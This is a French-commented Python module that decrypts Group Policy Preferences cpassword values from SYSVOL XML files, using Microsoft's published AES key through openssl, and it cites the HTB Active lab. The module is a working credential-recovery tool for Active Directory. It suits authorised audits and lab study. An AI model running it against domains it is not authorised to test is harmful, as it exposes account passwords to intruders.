"""
Déchiffrement des mots de passe GPP (Group Policy Preferences), stockés en clair-chiffré
dans Groups.xml, ScheduledTasks.xml, Services.xml, Drives.xml, DataSources.xml et
Printers.xml — typiquement trouvés dans un partage SYSVOL ou Replication lisible sans
compte (cas HTB Active).

La clé AES utilisée (`cpassword`) a été PUBLIÉE par Microsoft dans sa documentation
(MSDN, article sur les Group Policy Preferences) après la découverte de la faille :
ce n'est pas un secret à percer, n'importe qui peut déchiffrer n'importe quel
cpassword avec cette même clé (CVE-2014-1812 / MS14-025). D'où la mise en garde de
Microsoft elle-même : ne plus utiliser cpassword pour stocker un mot de passe.
"""

from __future__ import annotations

import base64
import binascii
import re
import subprocess

# Clé AES-256 publique (MSDN « [MS-GPPREF] »), identique pour tout le monde.
GPP_KEY_HEX = "4e9906e8fcb66cc9faf49310620ffee8f496e806cc057990209b09a433b66c1b"

# <Properties cpassword="…" userName="…" .../> (Groups.xml) ; runAs= (ScheduledTasks.xml) ;
# accountName= (DataSources.xml, Services.xml). On reste tolérant à l'ordre des attributs.
_PROPERTIES_TAG = re.compile(r"<Properties\b[^>]*\bcpassword=\"[^\"]*\"[^>]*/?>", re.I)
_ATTR = re.compile(r'(?<![\w-])([A-Za-z_][\w-]*)="([^"]*)"')
_USER_ATTRS = ("userName", "runAs", "accountName", "username")


def decrypt_cpassword(cpassword: str) -> str | None:
    """Le mot de passe en clair, ou None si ce n'est pas un cpassword valide."""
    cpassword = (cpassword or "").strip()
    if not cpassword:
        return None
    b64 = cpassword.replace("-", "+").replace("_", "/")
    b64 += "=" * (-len(b64) % 4)
    try:
        raw = base64.b64decode(b64, validate=False)
    except (binascii.Error, ValueError):
        return None
    if not raw or len(raw) % 16:
        return None                                     # AES-CBC : un multiple de 16 octets
    try:
        proc = subprocess.run(
            ["openssl", "enc", "-d", "-aes-256-cbc", "-K", GPP_KEY_HEX, "-iv", "0" * 32, "-nopad"],
            input=raw, capture_output=True, timeout=10)
    except (OSError, subprocess.TimeoutExpired, ValueError):
        return None
    if proc.returncode != 0 or not proc.stdout:
        return None
    data = proc.stdout
    n = data[-1]                                        # retrait du bourrage PKCS7
    if 1 <= n <= 16 and len(data) >= n and data[-n:] == bytes([n]) * n:
        data = data[:-n]
    try:
        plain = data.decode("utf-16-le")
    except UnicodeDecodeError:
        return None
    return plain if plain.isprintable() or plain == "" else None


def find_cpasswords(text: str, max_file: int = 2_000_000) -> list[dict]:
    """[{"user", "password"}] pour chaque cpassword déchiffrable trouvé dans un fichier GPP XML."""
    text = (text or "")[:max_file]
    out = []
    for m in _PROPERTIES_TAG.finditer(text):
        attrs = dict(_ATTR.findall(m.group(0)))
        plain = decrypt_cpassword(attrs.get("cpassword", ""))
        if plain is None:
            continue
        user = next((attrs[a] for a in _USER_ATTRS if attrs.get(a)), "")
        out.append({"user": user, "password": plain})
    return out
